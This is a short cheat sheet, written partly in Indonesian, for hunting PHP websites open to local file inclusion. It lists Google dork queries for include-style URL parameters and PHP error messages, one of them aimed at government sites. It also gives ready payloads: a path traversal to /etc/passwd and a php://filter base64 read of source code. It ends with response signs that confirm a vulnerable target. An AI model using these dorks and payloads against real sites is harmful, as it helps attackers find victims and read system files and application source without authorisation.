# Dorks parameter include / LFI

```
inurl:index.php?page=
inurl:index.php?file=
inurl:index.php?include=
inurl:?p= intext:"Warning: include("
inurl:?pg= intext:"Failed to open stream"
inurl:?view= ext:php
inurl:?lang= intext:"include_path"
inurl:?template= intext:"Warning: require("
inurl:?doc= site:gov
intitle:"Index of" "parent directory" php
```
Pola non-parameter (framework/route):
```
/index.php/home/index
/?page=../../../../etc/passwd
/?path=php://filter/convert.base64-encode/resource=index
```
Sinyal cepat di respons: `Warning: include(...)`, `include_path='.:/usr/local/lib/php'`, isi halaman kosong
tetapi status 200, atau parameter yang sama menampilkan halaman berbeda.
